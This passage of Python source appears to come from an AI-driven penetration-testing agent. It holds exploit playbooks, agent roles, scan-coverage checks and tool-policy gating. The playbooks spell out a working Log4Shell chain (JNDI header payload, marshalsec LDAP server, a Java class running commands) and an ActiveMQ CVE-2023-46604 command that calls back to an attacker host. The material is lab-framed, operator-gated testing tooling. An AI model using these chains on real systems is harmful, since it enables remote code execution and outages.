                "metasploit auxiliary/scanner/http/log4shell_scanner",
                "nuclei templates tagged log4j/log4shell/cve",
                "manual JNDI/OOB listener plus HTTP input-sink enumeration",
            ],
            "operator_lab_reference_playbook": [
                "When evidence shows the local Log4Shell lab marker or Log4j/JNDI hypothesis, use this as a reference workflow, adapting host/ports to the run: compile a Java 8 Exploit.class, serve it over HTTP from Kali, run marshalsec LDAPRefServer pointing to http://<lhost>:8000/#Exploit, then trigger a real logged input sink.",
                "A lab-proven sink for this target family is header X-Lab-Input with ${jndi:ldap://<lhost>:1389/Exploit}; query parameter q may fail if the application does not log it. Always enumerate real logged sinks before changing attack surfaces.",
                "If Kali HTTP logs GET /Exploit.class from the target, payload fetch is proven. A visual calc.exe launch is operator-confirmed proof, but classify it as command primitive/visual RCE evidence unless there is feedback-capable output or a session.",
                "If Metasploit Log4Shell modules repeatedly fail with no session, bind errors, handler timeouts, or a wrong sink, pivot to this run-scoped three-job skeleton via kali_bash_exec/local_shell_command: (1) mkdir -p /tmp/log4j-proof && write Exploit.java with Runtime.getRuntime().exec(<operator-approved command>) then javac -source 8 -target 8 Exploit.java and python3 -m http.server 8000 --bind 0.0.0.0; (2) java -cp /tmp/marshalsec/target/marshalsec-*-all.jar marshalsec.jndi.LDAPRefServer \"http://<lhost>:8000/#Exploit\" 1389; (3) curl 'http://<target>:8080/' -H 'X-Lab-Input: ${jndi:ldap://<lhost>:1389/Exploit}'. Then check the HTTP server log for GET /Exploit.class and record operator visual confirmation if the effect is visual.",
            ],
            "required_sequence": [
                "fingerprint web/service and form a vulnerability hypothesis",
                "start a benign lookup listener",
                "enumerate real input sinks: path, query, User-Agent, Referer, X-Forwarded-For, service-specific headers, body/form/json fields",
                "confirm lookup source host before payload delivery",
                "serve minimal payload/helper only after sink is proven",
                "prove command primitive with target-origin callback, target-readable proof, or feedback output",
            ],
            "evidence_labels": ["input_sink_found", "lookup_seen", "payload_fetch_seen", "command_executed", "impact_observed"],
        },
        {
            "family": "deserialization_or_protocol_rce",
            "examples": ["broker protocol RCE", "serialized payload loader", "framework module exploit"],
            "operator_lab_reference_playbook": [
                "For Apache ActiveMQ OpenWire CVE-2023-46604 candidates, first validate with a check/scanner or an OOB command-proof script. A lab-proven reference command is: python3 /tmp/amq46604_oob.py --rhost <target> --lhost <kali_lhost>.",
                "Interpret OOB proof stages carefully: target GET /poc.xml means the XML/config was loaded; target GET /l4-<COMPUTER>-<USER> means a blind command primitive executed and produced target-origin external evidence; no /poc.xml means trigger/service/payload path is wrong or the service is down.",
                "For L5 after command primitive, use an operator-selected impact such as stopping ActiveMQ, then verify before/after from Kali, for example nmap -p 61616,8161 <target>. Do not require a Metasploit session before considering blind primitive -> L5 in full_lab.",
                "If Metasploit ActiveMQ exploitation keeps returning no session, pivot to the operator-reviewed OOB reference skeleton via kali_bash_exec/local_shell_command: python3 /tmp/amq46604_oob.py --rhost <target> --lhost <kali_lhost>. For L5, run the same script with --cmd '<operator-approved Windows command>' and verify the effect with before/after nmap or another target-state observation.",
            ],
            "required_sequence": [
                "inspect reliable local module/source/schema before crafting wire payloads",
                "prepare listener/helper with unique ports and run-scoped artifacts",
                "trigger exploit and observe payload/config fetch or framework delivery",
                "if no session appears, reduce to minimal command proof before another equivalent session payload",
                "classify failure as trigger, listener, payload fetch, command, or observation failure",
            ],
            "evidence_labels": ["vulnerable", "payload_delivered", "command_primitive", "session_opened", "impact_observed"],
        },
        {
            "family": "web_management_or_default_auth",
            "examples": ["admin console", "default credential", "application management API"],
            "required_sequence": [
                "prove authentication or management capability with bounded candidates",
                "separate application control from OS command execution",
                "look for documented command/plugin/deploy/upload paths before calling it L4",
                "verify changes through before/after application or target state",
            ],
            "evidence_labels": ["auth_valid", "app_control", "os_command_output", "impact_observed"],
        },
        {
            "family": "broker_or_mq_surface",
            "examples": ["MQTT", "AMQP", "STOMP", "OpenWire"],
            "required_sequence": [
                "fingerprint protocol and product/version",
                "test anonymous/default access only within configured budget",
                "map management ports and protocol ports separately",
                "validate CVE or access path before exploit/control attempts",
            ],
            "evidence_labels": ["protocol_seen", "version_seen", "access_valid", "cve_validated", "command_primitive"],
        },
        {
            "family": "windows_remote_access",
            "examples": ["SMB", "WinRM", "RDP"],
            "required_sequence": [
                "enumerate host/domain/service safely",
                "use bounded credential candidates before asking operator",
                "for L4 require non-interactive remote command output, session, or target-readable proof",
                "for L5 verify service/process/network before/after from Kali",
            ],
            "evidence_labels": ["credential_valid", "remote_command_output", "session_opened", "impact_observed"],
        },
    ]


def _agent_role_workflow() -> list[dict[str, str]]:
    return [
        {
            "role": "Recon Cartographer",
            "responsibility": "Complete broad target discovery, per-port service/version fingerprinting, and HTTP host:port probing before branch selection.",
        },
        {
            "role": "Vulnerability Analyst",
            "responsibility": "Turn versioned fingerprints into explicit hypotheses and validation plans without letting local dependency failures count as L3.",
        },
        {
            "role": "Exploit Engineer",
            "responsibility": "Choose or write minimal PoC/helpers from reliable module/source evidence; prefer command primitive proof before repeating equivalent session payloads.",
        },
        {
            "role": "Proof Engineer",
            "responsibility": "Manage listener, payload/helper, trigger, callback, session, and before/after checks as a staged proof loop with distinct jobs/sessions.",
        },
        {
            "role": "Evidence Judge",
            "responsibility": "Classify evidence source as local output, target callback, target-readable proof, remote command output, session, impact before/after, or operator visual confirmation.",
        },
        {
            "role": "Operator Liaison",
            "responsibility": "Ask the operator only at durable branch points: L3 focus, post-primitive direction, or concrete L5 impact objective.",
        },
    ]


def _has_full_service_discovery_observation(state: RunState) -> bool:
    for observation in state.observations:
        tool_id = observation.tool_id
        args = observation.request_arguments if isinstance(observation.request_arguments, dict) else {}
        if tool_id == "nmap_scan":
            profile = str(args.get("scan_profile") or "").lower()
            ports = args.get("ports")
            if profile == "full_tcp" or (profile in {"service_version", "safe_scripts"} and not ports):
                return True
        if tool_id == "nmap_service_scan" and not args.get("ports"):
            return True
    return False


def _has_targeted_service_followup_observation(state: RunState) -> bool:
    for observation in state.observations:
        tool_id = observation.tool_id
        args = observation.request_arguments if isinstance(observation.request_arguments, dict) else {}
        if tool_id == "nmap_scan":
            profile = str(args.get("scan_profile") or "").lower()
            if profile in {"service_version", "safe_scripts"} and bool(args.get("ports")):
                return True
        if tool_id == "nmap_service_scan" and bool(args.get("ports")):
            return True
    return False


def _http_fingerprint_gaps(state: RunState) -> list[int]:
    gaps: list[int] = []
    for service in state.services:
        if service.state != "open" or not _is_http_like_service_for_coverage(service):
            continue
        if not _has_http_fingerprint_for_service(state, service.host, service.port):
            gaps.append(service.port)
    return sorted(set(gaps))


def _is_http_like_service_for_coverage(service: Any) -> bool:
    text = " ".join(
        str(getattr(service, key, "") or "")
        for key in ("service", "product", "banner")
    ).lower()
    return int(getattr(service, "port", 0) or 0) in {80, 443, 8080, 8081, 8000, 8008, 8443, 8888, 9000} or any(
        token in text for token in ("http", "https", "www", "web", "jetty", "tomcat", "jboss", "servlet")
    )


def _has_http_fingerprint_for_service(state: RunState, host: str, port: int) -> bool:
    for observation in state.observations:
        if observation.tool_id not in {"curl_http_probe", "whatweb_fingerprint", "httpx_probe"}:
            continue
        args = observation.request_arguments if isinstance(observation.request_arguments, dict) else {}
        values: list[str] = []
        for key in ("url", "urls_or_hosts", "target"):
            value = args.get(key)
            if isinstance(value, (list, tuple, set)):
                values.extend(str(item) for item in value)
            elif value:
                values.append(str(value))
        text = " ".join(values)
        if host and host not in text:
            continue
        if port == 80 and (":80" in text or ("http://" in text and ":443" not in text)):
            return True
        if port == 443 and (":443" in text or "https://" in text):
            return True
        if port not in {80, 443} and f":{port}" in text:
            return True
    return False


def _active_control_proof_attempts(state: RunState, *, max_items: int = 5) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for attempt in reversed(state.control_proof_attempts):
        if attempt.status != "active":
            continue
        rows.append(
            {
                "id": attempt.id,
                "target": attempt.target,
                "service": attempt.service,
                "module": attempt.module,
                "cve": attempt.cve,
                "payload": attempt.payload,
                "delivery_url": attempt.delivery_url,
                "command": attempt.command,
                "source_tool_id": attempt.source_tool_id,
                "required_next_steps": attempt.required_next_steps,
                "blocked_low_priority_tools": attempt.blocked_low_priority_tools,
                "updated_step": attempt.updated_step,
                "evidence": attempt.evidence[-2:],
            }
        )
        if len(rows) >= max_items:
            break
    return rows


def _credential_candidate_status(state: RunState) -> dict[str, Any]:
    observed_candidate_services: set[str] = set()
    tried_credential_tools: set[str] = set()
    credential_related_failures: list[str] = []
    for observation in state.observations:
        if observation.tool_id == "credential_candidate_query":
            for finding in observation.parsed_findings:
                service = str(finding.get("service") or "").strip()
                if service:
                    observed_candidate_services.add(service)
        if observation.tool_id in {
            "smbclient_enum",
            "enum4linux_ng",
            "netexec_protocol_enum",
            "xfreerdp_connect_check",
            "evil_winrm_connect_check",
            "hydra_configured_credential_check",
            "curl_http_probe",
        }:
            tried_credential_tools.add(observation.tool_id)
            if observation.failure_category:
                credential_related_failures.append(f"{observation.tool_id}:{observation.failure_category}")
    open_ports = {service.port for service in state.services if service.state == "open"}
    suggested_services = []
    if 445 in open_ports:
        suggested_services.append("smb")
    if 5985 in open_ports or 5986 in open_ports:
        suggested_services.append("winrm")
    if 3389 in open_ports:
        suggested_services.append("rdp")
    if any(_is_http_auth_candidate(service) for service in state.services if service.state == "open"):
        suggested_services.append("http")
    missing_queries = [service for service in suggested_services if service not in observed_candidate_services]
    return {
        "candidate_queries_seen_for": sorted(observed_candidate_services),
        "suggested_candidate_queries": missing_queries,
        "credential_tools_tried": sorted(tried_credential_tools),
        "recent_credential_failures": credential_related_failures[-6:],
        "operator_input_rule": (
            "If suggested_candidate_queries is not empty, query those services before asking the operator for passwords. "
            "After candidates are returned, try bounded candidates through registered tools within mode/policy budget."
        ),
    }


def _is_http_auth_candidate(service: Any) -> bool:
    if service.port in {5985, 5986}:
        return False
    text = " ".join(
        str(getattr(service, key, "") or "")
        for key in ("service", "product", "banner")
    ).lower()
    return any(token in text for token in ("http", "https", "www", "web"))


def _skill_recommendation_rows(recommendations: list[dict[str, Any]], *, max_items: int) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for item in recommendations[:max_items]:
        if not isinstance(item, dict):
            continue
        rows.append(
            {
                "name": str(item.get("name") or ""),
                "score": int(item.get("score") or 0),
                "source_run_id": str(item.get("source_run_id") or ""),
                "mode": str(item.get("mode") or ""),
                "summary": str(item.get("summary") or "")[:180],
                "guidance_preview": str(item.get("guidance_preview") or "")[:220],
                "recommendation_reasons": list(item.get("recommendation_reasons") or [])[:6],
            }
        )
    return rows


def _tool_policy_rows(tools: list[Any], mode: str) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for tool in tools:
        status = tool_mode_status(tool, mode)
        rows.append(
            {
                "id": tool.id,
                "risk_level": tool.risk_level,
                "required_mode": status["required_mode"],
                "mode_status": status["status"],
                "mode_status_reason": status["reason"],
            }
        )
    return rows


def _tool_policy_groups(rows: list[dict[str, Any]]) -> dict[str, list[str]]:
    grouped = {"callable": [], "requires_human_gate": [], "blocked_by_mode": []}
    for row in rows:
        status = str(row.get("mode_status") or "")
        if status in grouped:
            grouped[status].append(str(row.get("id") or ""))
    return grouped


def _tool_mode_fields(tool: Any, mode: str) -> dict[str, Any]:
    status = tool_mode_status(tool, mode)
    return {
        "required_mode": status["required_mode"],
        "mode_status": status["status"],
        "mode_status_reason": status["reason"],
    }
